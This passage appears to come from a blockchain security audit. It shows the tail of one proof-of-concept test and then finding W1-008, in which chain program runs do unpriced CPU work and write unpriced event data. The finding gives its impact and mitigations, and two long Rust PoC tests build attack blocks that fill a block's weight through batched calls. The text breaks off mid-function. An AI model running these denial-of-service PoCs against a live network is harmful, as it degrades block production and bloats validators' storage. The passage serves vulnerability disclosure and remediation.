    let genesis_hash = fresh().execute_with(|| frame_system::BlockHash::<Runtime>::get(0));
    let unregistered = H256::repeat_byte(0xEE);
    assert_eq!(stored, 350_456);
    println!("registered topology: {stored} bytes");

    // Compile the runtime once, so the timings below exclude it.
    try_call(&executor, &mut fresh(), "Core_version", &[], CallContext::Offchain)
        .expect("runtime loads");

    // 1. The difficulty query decodes the topology on every call.
    let per_call = |hash: H256| {
        let rounds = 50;
        let mut total = 0.0;
        for _ in 0..rounds {
            let (out, secs) = timed(
                &executor,
                &mut fresh(),
                "QuantumPowApi_difficulty_for",
                &hash.encode(),
                CallContext::Offchain,
            );
            out.expect("the query runs");
            total += secs;
        }
        total / rounds as f64
    };
    println!(
        "difficulty_for: {:.2} ms per call ({:.2} ms for an unregistered hash)",
        per_call(topology_hash) * 1e3,
        per_call(unregistered) * 1e3
    );

    // 2. Pool validation of unsigned batches. Each is rejected without a fee,
    //    but only after one full decode per inner call.
    let validate = |hash: H256, n: usize| {
        let xt = bare_batch(hash, n);
        let len = xt.encoded_size();
        let data = (TransactionSource::External, &xt, genesis_hash).encode();
        let (out, secs) = timed(
            &executor,
            &mut fresh(),
            "TaggedTransactionQueue_validate_transaction",
            &data,
            CallContext::Offchain,
        );
        let validity = TransactionValidity::decode(&mut &out.expect("validation runs")[..]).unwrap();
        (len, secs, validity)
    };
    let rejected: TransactionValidity =
        Err(TransactionValidityError::Unknown(UnknownTransaction::NoUnsignedValidator));
    let mut big_secs = 0.0;
    for n in [10_922, BIG] {
        let (len, secs, validity) = validate(topology_hash, n);
        assert_eq!(validity, rejected);
        println!("pool, unsigned batch of {n:>6} ({len:>9} bytes): rejected after {secs:.3} s, no fee");
        big_secs = secs;
    }
    let (_, control, validity) = validate(unregistered, BIG);
    assert_eq!(validity, rejected);
    println!("pool, same {BIG} batch naming an unregistered topology: rejected after {control:.3} s");
    assert!(big_secs > 5.0 * control, "the cost comes from decoding the topology");

    // 3. The fee estimate does the same work and reports a fee of zero.
    let xt = bare_batch(topology_hash, 1_000);
    let len = xt.encoded_size() as u32;
    let (out, secs) = timed(
        &executor,
        &mut fresh(),
        "TransactionPaymentApi_query_info",
        &(&xt, len).encode(),
        CallContext::Offchain,
    );
    let info =
        pallet_transaction_payment::RuntimeDispatchInfo::<Balance>::decode(&mut &out.unwrap()[..])
            .unwrap();
    assert_eq!(info.partial_fee, 0);
    println!(
        "query_info, unsigned batch of 1,000: {secs:.3} s, fee {}, declared weight {:.1} s",
        info.partial_fee,
        info.weight.ref_time() as f64 / 1e12
    );

    // 4. A block author carries the batch in its own block.
    let author = |xts: &[UncheckedExtrinsic]| {
        let mut state = fresh();
        let header = header_for(genesis_hash);
        try_call(&executor, &mut state, "Core_initialize_block", &header.encode(), CallContext::Onchain)
            .expect("initialize");
        let applied: Vec<ApplyExtrinsicResult> = xts
            .iter()
            .map(|xt| {
                let out = try_call(
                    &executor,
                    &mut state,
                    "BlockBuilder_apply_extrinsic",
                    &xt.encode(),
                    CallContext::Onchain,
                )
                .expect("apply does not trap");
                ApplyExtrinsicResult::decode(&mut &out[..]).unwrap()
            })
            .collect();
        let out = try_call(&executor, &mut state, "BlockBuilder_finalize_block", &[], CallContext::Onchain)
            .expect("finalize");
        (Header::decode(&mut &out[..]).unwrap(), applied)
    };
    let import = |block: &Block| {
        timed(&executor, &mut fresh(), "Core_execute_block", &block.encode(), CallContext::Onchain)
    };

    // 4a. The largest batch whose declared weight fits a block: 12 calls. It
    //     is included, fails with BadOrigin, and every peer imports the block.
    let fits = (1..=64)
        .take_while(|&k| author(&[timestamp(), bare_batch(topology_hash, k)]).1[1].is_ok())
        .last()
        .expect("at least one call fits");
    let xts = vec![timestamp(), bare_batch(topology_hash, fits)];
    let (header, applied) = author(&xts);
    assert_eq!(applied[1], Ok(Err(DispatchError::BadOrigin)));
    let (imported, _) = import(&Block { header, extrinsics: xts });
    imported.expect("a block with a fitting batch imports");
    println!("block, unsigned batch of {fits}: included, fails with BadOrigin, imports");

    // 4b. One more call fails CheckWeight, so an honest author drops it. A
    //     modified author keeps a big batch anyway, and every peer decodes
    //     every inner topology before it rejects the whole block.
    let (_, applied) = author(&[timestamp(), bare_batch(topology_hash, fits + 1)]);
    assert_eq!(
        applied[1],
        Err(TransactionValidityError::Invalid(InvalidTransaction::ExhaustsResources))
    );
    println!("block, unsigned batch of {}: {:?}", fits + 1, applied[1]);
    let (header, _) = author(&[timestamp()]);
    let block = Block {
        header,
        extrinsics: vec![timestamp(), bare_batch(topology_hash, BIG)],
    };
    let (imported, secs) = import(&block);
    let error = imported.expect_err("peers reject the block");
    assert!(!error.contains("Failed to allocate memory"), "{error}");
    println!(
        "block, unsigned batch of {BIG}: every peer rejects it after {secs:.3} s: {}",
        error.lines().next().unwrap_or_default()
    );
}
```

Run it from the repository root. The Wasm runtime is built with Rust 1.95.0, because with Rust 1.96 it fails to link (`undefined symbol: ext_misc_print_utf8_version_1`). Use `--release` for representative timings:

```bash
rustup toolchain install 1.95.0 --target wasm32v1-none --component rust-src
WASM_BUILD_TOOLCHAIN=1.95.0 cargo test --release -p quip-protocol-runtime --test topology_decode_poc -- --nocapture
```

Output on an Apple M4 Pro:

```text
running 1 test
registered topology: 350456 bytes
difficulty_for: 0.24 ms per call (0.06 ms for an unregistered hash)
pool, unsigned batch of  10922 (  1168663 bytes): rejected after 1.192 s, no fee
pool, unsigned batch of  74500 (  7971511 bytes): rejected after 8.069 s, no fee
pool, same 74500 batch naming an unregistered topology: rejected after 0.158 s
query_info, unsigned batch of 1,000: 0.116 s, fee 0, declared weight 106.7 s
block, unsigned batch of 12: included, fails with BadOrigin, imports
block, unsigned batch of 13: Err(Invalid(ExhaustsResources))
block, unsigned batch of 74500: every peer rejects it after 8.152 s: Execution aborted due to trap: wasm trap: wasm `unreachable` instruction executed
test test_POC_FreeProofBatchDecodesTopologyPerCall ... ok

test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 18.29s
```

<a id="w1-008"></a>

### W1-008: Running a chain program does unpriced CPU work and writes permanent data that its fee never covers

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `008-running-a-chain-program-does-unpriced-cpu-work-and-writes-pe.md` |

Running a chain program does unpriced CPU work and writes permanent data that its fee never covers

#### Summary

A chain program can be run in a way that makes every node do far more work, and store far more permanent data, than the run is charged for. One ordinary account can repeat this every block for a small fee, which forces block authors past their time slot and grows archive storage by hundreds of gigabytes per day.

#### Description

The chain lets any account store a small program and run it. Each run is priced by two things: how many bytes the program is, and how many steps it executes ([lib.rs:631-636](quip-validator/pallets/xqvm/src/lib.rs#L631-L636), refunded at [lib.rs:702-707](quip-validator/pallets/xqvm/src/lib.rs#L702-L707)).

```rust
#[pallet::weight(
    T::WeightInfo::execute(T::MaxProgramSize::get())
        .saturating_add(T::WeightPerStep::get().saturating_mul(*step_limit))
)]
```

The price never looks at two things the caller fully controls. One is how many jump targets the program has. The other is how many output slots the caller asks the run to return. Both carry real cost, and both are free.

This has two flavors. They share the same root cause, but they do different damage and need different fixes.

##### Flavor one: unpriced CPU work

Before a run executes a single step, the interpreter builds a text label for every jump target in the program ([vm.rs:711](xqvm-0.4.0/src/vm.rs#L711) calling [stream.rs:179-191](xqvm-0.4.0/src/bytecode/stream.rs#L179-L191)). It then checks that label table on every instruction it reads ([stream.rs:302](xqvm-0.4.0/src/bytecode/stream.rs#L302)).

These labels are never used. Jumps resolve through a separate table, so the label work is pure waste.

None of it is charged. The step counter only starts after the labels are built, and the per-step price was measured on a program with no jump targets, so the per-instruction label check is not in it either.

Inside the on-chain runtime every one of these string allocations is a call out to the host. A program at the maximum of 2,048 basic blocks ([configs/mod.rs:480](quip-validator/runtime/src/configs/mod.rs#L480)) forces thousands of these per run, all free.

Measured on the real runtime, one such run does about 826 microseconds of work but is charged about 79 microseconds. A single looping step over those targets costs about 202 nanoseconds but is charged about 36 nanoseconds.

The gap compounds across a full block. A block filled with these runs is charged 1.5 seconds of work but really takes about 15.7 seconds to build and to import.

A block author has about 4 seconds to build a block before it is thrown away. A block that takes 15 seconds is discarded and the slot is lost.

One missed slot is not a permanent halt, because the next author is granted a longer window. Sustained, it drops the block rate the way a known underpriced opcode does, which is a liveness degradation rather than a stop.

##### Flavor two: unpriced permanent data

On a successful run, the result event copies out every output slot the caller requested, including slots the program never wrote, which are emitted as zeros ([lib.rs:684-700](quip-validator/pallets/xqvm/src/lib.rs#L684-L700)).

```rust
let outputs: BoundedVec<i64, T::MaxOutputSlots> = vm
    .outputs()
    .iter()
    .map(|r| match r {
        RegVal::Int(v) => *v,
        _ => 0i64,
    })
    .collect::<Vec<_>>()
    .try_into()
    .expect("output_slots <= MaxOutputSlots checked above");
```

The caller can ask for the maximum of 256 slots ([configs/mod.rs:496](quip-validator/runtime/src/configs/mod.rs#L496)) on a program that does nothing, and no weight term covers it. Each such run writes about 2 KB of event data for the base run fee.

A full block of these runs writes about 40 MB of events. The event store is kept in the block's final state, so any node that keeps history keeps every block's copy forever.

The chain's own validators run as archive nodes, which keep all of it. At the measured rate that is about 590 GB per day, and a different program shape pushes it higher.

Note that these two flavors are independent. The chain already links a newer interpreter elsewhere that drops the label map, so flavor one is fixed by a version bump. Flavor two lives in the pallet and survives that bump.

The live chain pins the old interpreter, so both flavors are present at the audited commit.

#### Impact (Medium)

An unprivileged account can spend about 21,600 QUIP per day to force block authors past their slot deadline, lowering the block rate for as long as it pays, and to add roughly 590 GB per day of permanent event data that archive validators keep forever.

#### Mitigation

- Bump `pallet-xqvm` to an `xqvm` version at or above `0.4.2`, whose run loop reads instructions without building a label map, which removes the CPU flavor.
- Add an output-slots term to the weight of `execute`, or only emit the slots the program actually wrote, so the event payload is paid for ([lib.rs:684-700](quip-validator/pallets/xqvm/src/lib.rs#L684-L700)).
- As defense in depth, add a per-target weight term to `execute` and charge the label work against the VM budget, so an underpriced interpreter cannot silently reappear.
- Add a runtime integrity test asserting that a full block of refunded `execute` calls wrapped in `Utility::batch` cannot perform more real work than the declared weight accounts for, so the declared-to-actual refund cannot recycle unmetered setup cost again.

#### Proof of Concept

The first runs on the pallet mock and shows the pricing gap directly. The second runs the real runtime compiled to Wasm, through the same executor a node uses, and shows the gap at block scale.

##### PoC 1: the charge ignores both labels and output slots

This test, appended to `quip-validator/pallets/xqvm/src/tests.rs`, runs two equal-length programs (2,047 jump targets versus 2,047 no-ops) and shows the same weight is charged while the target program does thousands of extra heap operations. It then shows that asking for the maximum output slots adds 8 bytes of event per slot at no extra charge. Run it with `cargo test -p pallet-xqvm --lib poc_target_labels -- --nocapture`.

```rust
// ── PoC: TARGET labels and output slots are not priced ───────────────────

/// Counts heap allocations and frees so the PoC can show work that no
/// weight term covers. Inside the Wasm runtime every one of these is a
/// host call (`sp-io` routes `alloc`/`dealloc` to `ext_allocator_*`).
mod poc_alloc {
    use std::alloc::{GlobalAlloc, Layout, System as Sys};
    use std::sync::atomic::{AtomicU64, Ordering};

    pub static ALLOCS: AtomicU64 = AtomicU64::new(0);
    pub static FREES: AtomicU64 = AtomicU64::new(0);

    pub struct Counting;

    unsafe impl GlobalAlloc for Counting {
        unsafe fn alloc(&self, layout: Layout) -> *mut u8 {
            ALLOCS.fetch_add(1, Ordering::Relaxed);
            unsafe { Sys.alloc(layout) }
        }
        unsafe fn dealloc(&self, ptr: *mut u8, layout: Layout) {
            FREES.fetch_add(1, Ordering::Relaxed);
            unsafe { Sys.dealloc(ptr, layout) }
        }
        unsafe fn realloc(&self, ptr: *mut u8, layout: Layout, new: usize) -> *mut u8 {
            // The Wasm runtime has no in-place realloc: it is alloc + copy + free.
            ALLOCS.fetch_add(1, Ordering::Relaxed);
            FREES.fetch_add(1, Ordering::Relaxed);
            unsafe { Sys.realloc(ptr, layout, new) }
        }
    }

    #[global_allocator]
    static COUNTING: Counting = Counting;

    pub fn snapshot() -> (u64, u64) {
        (ALLOCS.load(Ordering::Relaxed), FREES.load(Ordering::Relaxed))
    }
}

#[test]
fn poc_target_labels_and_output_slots_are_unpriced() {
    use codec::Encode;

    new_test_ext().execute_with(|| {
        System::set_block_number(1);

        // Two programs of identical length that both stop on their first
        // step: HALT then 2,047 TARGETs, and HALT then 2,047 NOPs.
        let mut with_targets = vec![HALT];
        with_targets.extend(vec![TARGET; 2_047]);
        let mut with_nops = vec![HALT];
        with_nops.extend(vec![NOP; 2_047]);
        let with_targets = raw_program(with_targets);
        let with_nops = raw_program(with_nops);
        assert_eq!(with_targets.len(), with_nops.len());
        let (h_targets, h_nops) = (program_hash(&with_targets), program_hash(&with_nops));

        // Both are accepted. The TARGET program sits exactly at the block bound.
        assert_eq!(
            ControlFlowShape::of(&with_targets[XQBC_HEADER_LEN..]).blocks,
            MaxProgramBlocks::get()
        );
        assert_ok!(Xqvm::store_program(RuntimeOrigin::signed(1), bounded(with_targets.clone())));
        assert_ok!(Xqvm::store_program(RuntimeOrigin::signed(1), bounded(with_nops)));

        // The run loop builds a label for every TARGET before it charges a step.
        let decoded = Program::decode(&with_targets).unwrap();
        let labels = xqvm::InstructionStream::from_program(&decoded).labels().len();
        assert_eq!(labels, 2_047);

        let run = |hash, slots: u32| {
            let before = poc_alloc::snapshot();
            let post = Xqvm::execute(RuntimeOrigin::signed(2), hash, BoundedVec::default(), slots, 1)
                .expect("program halts on its first step");
            let after = poc_alloc::snapshot();
            (
                post.actual_weight.expect("execute reports actual weight"),
                after.0 - before.0,
                after.1 - before.1,
            )
        };

        // 1. Labels: same charge, thousands of extra heap operations.
        let (w_nops, a_nops, f_nops) = run(h_nops, 0);
        let (w_targets, a_targets, f_targets) = run(h_targets, 0);
        println!("[labels] NOP program:    charged {} ps, {} allocs, {} frees", w_nops.ref_time(), a_nops, f_nops);
        println!("[labels] TARGET program: charged {} ps, {} allocs, {} frees", w_targets.ref_time(), a_targets, f_targets);
        println!(
            "[labels] extra heap operations for the same charge: {}",
            (a_targets + f_targets) - (a_nops + f_nops)
        );
        assert_eq!(w_targets, w_nops, "2,047 labels change nothing in the charge");
        assert!(a_targets >= a_nops + 2 * 2_047, "at least two extra allocations per label");

        // 2. Output slots: same charge, a bigger event of zeros.
        let event_bytes = || {
            System::read_events_no_consensus()
                .map(|record| record.encoded_size())
                .sum::<usize>()
        };
        System::reset_events();
        let (w_0, _, _) = run(h_nops, 0);
        let bytes_0 = event_bytes();
        System::reset_events();
        let (w_max, _, _) = run(h_nops, MaxOutputSlots::get());
        let bytes_max = event_bytes();
        let outputs = match System::read_events_no_consensus().last().map(|r| r.event.clone()) {
            Some(RuntimeEvent::Xqvm(Event::ProgramExecuted { outputs, .. })) => outputs.into_inner(),
            other => panic!("expected ProgramExecuted, got {other:?}"),
        };
        println!(
            "[events] output_slots=0: charged {} ps, event {} bytes; output_slots={}: charged {} ps, event {} bytes",
            w_0.ref_time(),
            bytes_0,
            MaxOutputSlots::get(),
            w_max.ref_time(),
            bytes_max
        );
        assert_eq!(w_max, w_0, "output slots change nothing in the charge");
        assert_eq!(outputs, vec![0i64; MaxOutputSlots::get() as usize], "every unset slot is emitted as 0");
        assert_eq!(bytes_max - bytes_0, 8 * MaxOutputSlots::get() as usize, "8 unpriced bytes per slot");
    });
}
```

##### PoC 2: the gap at block scale on the real runtime

This test, placed at `quip-validator/runtime/tests/xqvm_label_poc.rs`, builds and imports whole blocks through the Wasm executor a node uses. It fills the Normal weight class with single-step runs, each sized exactly as the weight check admits them, for three programs: a no-op control, the target-plus-slots attack, and a labels-only variant.

All three hold the same number of runs and are charged the same 1.5 seconds, but the attack block takes about 15.7 seconds to import and writes about 40 MB of events. It then compares the per-step cost of a loop over 2,047 targets against a loop over one target. Build with Rust 1.95.0 and run with `WASM_BUILD_TOOLCHAIN=1.95.0 cargo test --release -p quip-protocol-runtime --test xqvm_label_poc -- --nocapture`.

```rust
//! PoC: `pallet_xqvm::execute` does work and writes event bytes that its
//! weight never charges.
//!
//! The test runs the compiled Wasm runtime through `sc_executor::WasmExecutor`,
//! the executor the node uses, with the default heap. One ordinary funded
//! account stores four programs, then fills the Normal weight class of a block
//! with `Utility::batch` calls to `execute`, sized exactly as `CheckWeight`
//! admits them. Each block is built the way an author builds it (one
//! `BlockBuilder_apply_extrinsic` per transaction) and imported the way every
//! other node imports it (one `Core_execute_block`).
//!
//! * A, control: `HALT` then 2,047 `NOP`s, 0 output slots.
//! * B, attack:  `HALT` then 2,047 `TARGET`s, 256 output slots.
//! * C:          `HALT` then 2,047 `TARGET`s, 0 output slots (labels only).
//!
//! A, B and C are charged the same weight per call. Then two max-step loops
//! compare the per-step cost of a loop over 2,047 `TARGET`s with the same loop
//! over one `TARGET` and 2,046 `NOP`s.

use codec::{Decode, Encode};
use frame_support::{
    dispatch::{DispatchClass, GetDispatchInfo},
    traits::Get,
};
use quip_protocol_runtime::{
    native_tx_extension, Address, Block, Header, Nonce, Runtime, RuntimeCall, RuntimeGenesisConfig,
    Signature, SignedPayload, TxExtension, UncheckedExtrinsic, SLOT_DURATION, UNIT, WASM_BINARY,
};
use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
use sc_executor::WasmExecutor;
use sp_consensus_babe::{
    digests::{PreDigest, SecondaryPlainPreDigest},
    Slot, BABE_ENGINE_ID,
};
use sp_core::{
    traits::{CallContext, CodeExecutor, RuntimeCode, WrappedRuntimeCode},
    Pair as _, H256,
};
use sp_io::{SubstrateHostFunctions, TestExternalities};
use sp_runtime::{
    generic,
    traits::{BlakeTwo256, Hash as _, Header as _},
    ApplyExtrinsicResult, BuildStorage, Digest, DigestItem, StateVersion, Storage,
};
use std::time::Instant;

type Executor = WasmExecutor<SubstrateHostFunctions>;

const TARGET: u8 = 0x00;
const JUMP1: u8 = 0x01;
const NOP: u8 = 0xF0;
const HALT: u8 = 0xFF;

/// Wrap an instruction stream in the XQBC v1 container: magic, version, two
/// slot bytes, big-endian code length and CRC-32, then the code.
fn container(code: Vec<u8>) -> Vec<u8> {
    let crc = code.iter().fold(!0u32, |mut crc, &byte| {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 == 1 { (crc >> 1) ^ 0xEDB8_8320 } else { crc >> 1 };
        }
        crc
    });
    let mut out = b"XQBC".to_vec();
    out.extend([1, 0, 0]);
    out.extend((code.len() as u32).to_be_bytes());
    out.extend((!crc).to_be_bytes());
    out.extend(code);
    out
}

/// One runtime API call, made the way the node makes it.
fn call(executor: &Executor, state: &mut TestExternalities, method: &str, data: &[u8]) -> Vec<u8> {
    static CODE_HASH: std::sync::OnceLock<Vec<u8>> = std::sync::OnceLock::new();
    let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
    let fetcher = WrappedRuntimeCode(wasm.into());
    let code = RuntimeCode {
        code_fetcher: &fetcher,
        heap_pages: None,
        hash: CODE_HASH.get_or_init(|| sp_core::blake2_256(wasm).to_vec()).clone(),
    };
    let (result, native) = executor.call(&mut state.ext(), &code, method, data, CallContext::Onchain);
    assert!(!native, "{method} must run in Wasm");
    result.unwrap_or_else(|error| panic!("{method} failed: {error}"))
}

fn header_for(number: u32, parent: H256, slot: u64) -> Header {
    let pre_digest = PreDigest::SecondaryPlain(SecondaryPlainPreDigest {
        authority_index: 0,
        slot: Slot::from(slot),
    });
    Header::new(
        number,
        H256::zero(),
        H256::zero(),
        parent,
        Digest { logs: vec![DigestItem::PreRuntime(BABE_ENGINE_ID, pre_digest.encode())] },
    )
}

fn timestamp(slot: u64) -> UncheckedExtrinsic {
    generic::UncheckedExtrinsic::<Address, RuntimeCall, Signature, TxExtension>::new_bare(
        pallet_timestamp::Call::<Runtime>::set { now: SLOT_DURATION * slot }.into(),
    )
    .into()
}

fn execute(program_hash: H256, output_slots: u32, step_limit: u64) -> RuntimeCall {
    pallet_xqvm::Call::<Runtime>::execute {
        program_hash,
        calldata: Default::default(),
        output_slots,
        step_limit,
    }
    .into()
}

fn batch(program_hash: H256, output_slots: u32, calls: usize) -> RuntimeCall {
    pallet_utility::Call::<Runtime>::batch {
        calls: vec![execute(program_hash, output_slots, 1); calls],
    }
    .into()
}

struct Outcome {
    calls: usize,
    txs: usize,
    charged_s: f64,
    fee_quip: f64,
    author_s: f64,
    import_s: f64,
    events_mb: f64,
}

#[test]
#[allow(non_snake_case)]
fn test_POC_ExecuteChargesNeitherLabelsNorOutputSlots() {
    let executor = Executor::builder().build();

    // Setup: one ordinary account. No role, no privilege.
    let attacker = HybridPair::from_seed_slice(&[0xA7; 32]).expect("valid seed");
    let attacker_id = account_id_from_public(&attacker.public());
    let genesis: Storage = RuntimeGenesisConfig {
        balances: pallet_balances::GenesisConfig {
            balances: vec![(attacker_id.clone(), 1_000 * UNIT)],
            ..Default::default()
        },
        ..Default::default()
    }
    .build_storage()
    .expect("genesis builds");
    let genesis_hash =
        TestExternalities::new(genesis.clone()).execute_with(|| frame_system::BlockHash::<Runtime>::get(0));

    let sign = |call: RuntimeCall, nonce: Nonce| -> UncheckedExtrinsic {
        TestExternalities::new(genesis.clone()).execute_with(|| {
            let ext = native_tx_extension(generic::Era::Immortal, nonce, 0);
            let payload = SignedPayload::new(call.clone(), ext.clone()).expect("payload builds");
            let signature = payload.using_encoded(|bytes| HybridTxSignature::sign(&attacker, bytes));
            generic::UncheckedExtrinsic::new_signed(call, Address::Id(attacker_id.clone()), signature, ext).into()
        })
    };

    // The four programs. A, B and C are the same 2,063 bytes and stop on step 1.
    let mut halt_nops = vec![HALT];
    halt_nops.extend(vec![NOP; 2_047]);
    let mut halt_targets = vec![HALT];
    halt_targets.extend(vec![TARGET; 2_047]);
    let mut loop_targets = vec![TARGET; 2_047];
    loop_targets.extend([JUMP1, 0]);
    let mut loop_nops = vec![TARGET];
    loop_nops.extend(vec![NOP; 2_046]);
    loop_nops.extend([JUMP1, 0]);
    let programs: Vec<Vec<u8>> =
        [halt_nops, halt_targets, loop_targets, loop_nops].into_iter().map(container).collect();
    assert_eq!(programs[0].len(), 2_063);
    assert_eq!(programs[0].len(), programs[1].len());
    assert_eq!(programs[2].len(), programs[3].len());
    let hashes: Vec<H256> = programs.iter().map(|p| BlakeTwo256::hash(p)).collect();
    let (h_nops, h_targets, h_loop_targets, h_loop_nops) = (hashes[0], hashes[1], hashes[2], hashes[3]);

    // Block 1: store all four through the extrinsic, so the verifier accepts them.
    let mut state = TestExternalities::new(genesis.clone());
    call(&executor, &mut state, "Core_initialize_block", &header_for(1, genesis_hash, 1).encode());
    let mut xts = vec![timestamp(1)];
    for (nonce, bytecode) in programs.iter().enumerate() {
        xts.push(sign(
            pallet_xqvm::Call::<Runtime>::store_program { bytecode: bytecode.clone().try_into().unwrap() }.into(),
            nonce as Nonce,
        ));
    }
    for xt in &xts {
        let out = call(&executor, &mut state, "BlockBuilder_apply_extrinsic", &xt.encode());
        assert_eq!(ApplyExtrinsicResult::decode(&mut &out[..]).unwrap(), Ok(Ok(())));
    }
    let out = call(&executor, &mut state, "BlockBuilder_finalize_block", &[]);
    let block1 = Block { header: Header::decode(&mut &out[..]).unwrap(), extrinsics: xts };
    let mut parent_state = TestExternalities::new(genesis.clone());
    call(&executor, &mut parent_state, "Core_execute_block", &block1.encode());
    parent_state.commit_all().expect("commit");
    let (raw, root) = parent_state.into_raw_snapshot();
    let parent = || TestExternalities::from_raw_snapshot(raw.clone(), root, StateVersion::V1);
    let parent_hash = block1.header.hash();
    let first_nonce = programs.len() as Nonce;
    for hash in &hashes {
        assert!(parent().execute_with(|| pallet_xqvm::Programs::<Runtime>::contains_key(hash)));
    }

    let limits = <Runtime as frame_system::Config>::BlockWeights::get();
    let normal = limits.get(DispatchClass::Normal);
    let (max_total, max_ext, base_ext) =
        (normal.max_total.unwrap(), normal.max_extrinsic.unwrap(), normal.base_extrinsic);
    let normal_used =
        |s: &mut TestExternalities| s.execute_with(|| *frame_system::BlockWeight::<Runtime>::get().get(DispatchClass::Normal));
    let free_balance = |s: &mut TestExternalities| s.execute_with(|| frame_system::Account::<Runtime>::get(&attacker_id).data.free);
    let events_bytes = |s: &mut TestExternalities| {
        s.execute_with(|| {
            sp_io::storage::get(&frame_support::storage::storage_prefix(b"System", b"Events"))
                .map(|v| v.len())
                .unwrap_or(0)
        })
    };

    // Author block 2 from `xts`, then import it on a fresh copy of the parent.
    let author_and_import = |xts: Vec<UncheckedExtrinsic>, s: &mut TestExternalities| -> (f64, f64, Block) {
        let start = Instant::now();
        for xt in &xts {
            let out = call(&executor, s, "BlockBuilder_apply_extrinsic", &xt.encode());
            let result = ApplyExtrinsicResult::decode(&mut &out[..]).unwrap();
            assert!(result.is_ok(), "{result:?}");
        }
        let out = call(&executor, s, "BlockBuilder_finalize_block", &[]);
        let author_s = start.elapsed().as_secs_f64();
        let mut extrinsics = vec![timestamp(2)];
        extrinsics.extend(xts);
        let block = Block { header: Header::decode(&mut &out[..]).unwrap(), extrinsics };
        let mut peer = parent();
        let start = Instant::now();
        call(&executor, &mut peer, "Core_execute_block", &block.encode());
        (author_s, start.elapsed().as_secs_f64(), block)
    };

    // Fill the Normal class with batches of single-step `execute` calls,
    // largest first, each sized to the headroom `CheckWeight` leaves.
    let open_block = || {
        let mut s = parent();
        call(&executor, &mut s, "Core_initialize_block", &header_for(2, parent_hash, 2).encode());
        let out = call(&executor, &mut s, "BlockBuilder_apply_extrinsic", &timestamp(2).encode());
        assert_eq!(ApplyExtrinsicResult::decode(&mut &out[..]).unwrap(), Ok(Ok(())));
        s
    };
    let fill = |program: H256, output_slots: u32| -> Outcome {
        // Size every batch on a scratch copy, reading the real `BlockWeight`
        // after each one, so the timed run below is pure authoring.
        let mut scratch = open_block();
        let declared = |c: usize, nonce: Nonce| sign(batch(program, output_slots, c), nonce).get_dispatch_info().total_weight().ref_time();
        let mut nonce = first_nonce;
        let mut xts = Vec::new();
        let mut calls = 0usize;
        loop {
            let room = max_total
                .ref_time()
                .saturating_sub(normal_used(&mut scratch).ref_time())
                .saturating_sub(base_ext.ref_time())
                .min(max_ext.ref_time());
            let (one, two) = (declared(1, nonce), declared(2, nonce));
            if one > room {
                break;
            }
            let per_call = two - one;
            let mut c = ((room - (one - per_call)) / per_call) as usize;
            while c > 1 && declared(c, nonce) > room {
                c -= 1;
            }
            let xt = sign(batch(program, output_slots, c), nonce);
            let out = call(&executor, &mut scratch, "BlockBuilder_apply_extrinsic", &xt.encode());
            assert_eq!(ApplyExtrinsicResult::decode(&mut &out[..]).unwrap(), Ok(Ok(())));
            xts.push(xt);
            calls += c;
            nonce += 1;
        }
        let txs = xts.len();
        let mut s = open_block();
        let balance_before = free_balance(&mut s);
        let (author_s, import_s, _block) = author_and_import(xts, &mut s);
        let charged = normal_used(&mut s);
        Outcome {
            calls,
            txs,
            charged_s: charged.ref_time() as f64 / 1e12,
            fee_quip: (balance_before - free_balance(&mut s)) as f64 / UNIT as f64,
            author_s,
            import_s,
            events_mb: events_bytes(&mut s) as f64 / 1e6,
        }
    };

    let a = fill(h_nops, 0);
    let b = fill(h_targets, 256);
    let c = fill(h_targets, 0);
    for (name, o) in [("A control (NOPs, 0 slots)   ", &a), ("B attack (TARGETs, 256 slots)", &b), ("C labels only (TARGETs, 0)  ", &c)] {
        println!(
            "[block] {name}: {} execute calls in {} batches | charged {:.3} s | fee {:.3} QUIP | author {:.2} s | import {:.2} s | System::Events {:.1} MB",
            o.calls, o.txs, o.charged_s, o.fee_quip, o.author_s, o.import_s, o.events_mb
        );
    }
    println!(
        "[block] per call, real vs charged: A {:.1} us, B {:.1} us, C {:.1} us, charged {:.1} us",
        a.import_s * 1e6 / a.calls as f64,
        b.import_s * 1e6 / b.calls as f64,
        c.import_s * 1e6 / c.calls as f64,
        a.charged_s * 1e6 / a.calls as f64,
    );
    assert_eq!(a.calls, b.calls, "the attack block holds exactly as many calls as the control");
    assert!((a.charged_s - b.charged_s).abs() < 1e-6, "and is charged exactly the same weight");
    assert!(b.events_mb > 40.0, "tens of MB of events for the same fee");
    assert!(c.import_s > a.import_s, "labels cost real time");

    // Per step: two max-step loops per block, each failing on its step limit
    // (the failure path keeps the full charge).
    // Two transactions at `MaxStepLimit` overshoot the class by their base
    // extrinsic weight, so use the largest step count at which two fit.
    let limit: u64 = <Runtime as pallet_xqvm::Config>::MaxStepLimit::get();
    let step_weight = <Runtime as pallet_xqvm::Config>::WeightPerStep::get().ref_time();
    let at_limit = sign(execute(h_loop_targets, 0, limit), first_nonce).get_dispatch_info().total_weight().ref_time();
    let per_tx_budget = max_total.ref_time() / 2 - base_ext.ref_time();
    let max_steps = limit - at_limit.saturating_sub(per_tx_budget).div_ceil(step_weight);
    let per_step = |program: H256| -> (f64, f64, f64) {
        let mut s = open_block();
        let xts = vec![
            sign(execute(program, 0, max_steps), first_nonce),
            sign(execute(program, 0, max_steps), first_nonce + 1),
        ];
        let (author_s, import_s, _) = author_and_import(xts, &mut s);
        let charged = normal_used(&mut s).ref_time() as f64 / 1e12;
        (charged, author_s, import_s)
    };
    let (charged_d, author_d, import_d) = per_step(h_loop_targets);
    let (charged_e, author_e, import_e) = per_step(h_loop_nops);
    let steps = 2.0 * max_steps as f64;
    println!(
        "[steps] 2 x {max_steps} steps, loop over 2,047 TARGETs: charged {charged_d:.3} s | author {author_d:.2} s | import {import_d:.2} s | {:.1} ns/step",
        import_d * 1e9 / steps
    );
    println!(
        "[steps] 2 x {max_steps} steps, loop over 1 TARGET + NOPs: charged {charged_e:.3} s | author {author_e:.2} s | import {import_e:.2} s | {:.1} ns/step",
        import_e * 1e9 / steps
    );
    println!(
        "[steps] charged per step: {:.1} ns",
        <Runtime as pallet_xqvm::Config>::WeightPerStep::get().ref_time() as f64 / 1e3
    );
